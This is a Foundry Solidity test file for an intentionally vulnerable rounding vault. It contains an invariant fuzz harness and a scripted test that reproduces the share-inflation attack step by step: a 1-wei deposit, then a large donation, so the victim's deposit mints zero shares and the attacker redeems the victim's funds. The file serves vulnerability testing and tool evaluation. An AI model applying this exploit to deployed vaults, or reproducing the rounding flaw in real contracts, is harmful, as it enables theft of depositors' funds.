// SPDX-License-Identifier: LicenseRef-QEDRA-Proprietary
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {BareERC20} from "../src/S1_BareERC20.sol";
import {RoundingVault} from "../src/S2_RoundingVault.sol";

/// Unguided invariant fuzzing: random deposits/donations/redemptions by two actors.
contract S2Handler is Test {
    BareERC20 public token;
    RoundingVault public vault;
    address[2] public actors = [address(0xA11CE), address(0xB0B)];
    bool public zeroShareDeposit; // ghost: a positive deposit minted 0 shares

    constructor() {
        token = new BareERC20("U", "U", 18);
        vault = new RoundingVault(token);
        for (uint256 i = 0; i < 2; ++i) {
            token.mint(actors[i], 1e24);
            vm.prank(actors[i]);
            token.approve(address(vault), type(uint256).max);
        }
    }

    function deposit(uint256 who, uint256 amt) external {
        address a = actors[who % 2];
        amt = bound(amt, 1, token.balanceOf(a));
        vm.prank(a);
        uint256 shares = vault.deposit(amt, a);
        if (shares == 0) zeroShareDeposit = true;
    }

    function donate(uint256 who, uint256 amt) external {
        address a = actors[who % 2];
        amt = bound(amt, 0, token.balanceOf(a));
        vm.prank(a);
        token.transfer(address(vault), amt);
    }

    function redeem(uint256 who, uint256 shares) external {
        address a = actors[who % 2];
        shares = bound(shares, 0, vault.balanceOf(a));
        vm.prank(a);
        vault.redeem(shares, a);
    }
}

contract S2Test is Test {
    S2Handler handler;

    function setUp() public {
        handler = new S2Handler();
        targetContract(address(handler));
    }

    /// Property: a positive deposit never mints zero shares. Violated by the inflation attack, but only if the fuzzer
    /// happens to order deposit(tiny) -> donate(large) -> deposit(<= donation). Whether unguided fuzzing finds it is
    /// exactly what this spike measures; see spikes/toolchain-foundry.md.
    function invariant_no_zero_share_deposit() public view {
        assertFalse(handler.zeroShareDeposit());
    }

    /// The exploit, written out. This is the shape of a QEDRA reproduction (rule 3).
    function test_QEDRA_share_inflation() public {
        BareERC20 token = new BareERC20("U", "U", 18);
        RoundingVault vault = new RoundingVault(token);
        address attacker = address(0xBAD);
        address victim = address(0x71C);
        token.mint(attacker, 10_000e18 + 1);
        token.mint(victim, 10_000e18);

        vm.startPrank(attacker);
        token.approve(address(vault), type(uint256).max);
        vault.deposit(1, attacker); // 1 wei -> 1 share
        token.transfer(address(vault), 10_000e18); // donate: share price = 10_000e18 + 1
        vm.stopPrank();

        vm.startPrank(victim);
        token.approve(address(vault), type(uint256).max);
        uint256 victimShares = vault.deposit(10_000e18, victim); // floor(1e22 * 1 / (1e22 + 1)) = 0
        vm.stopPrank();
        assertEq(victimShares, 0, "victim minted 0 shares");

        vm.prank(attacker);
        uint256 out = vault.redeem(1, attacker);
        assertEq(out, 20_000e18 + 1, "attacker takes the victim's deposit");
        assertEq(token.balanceOf(victim), 0);
    }
}
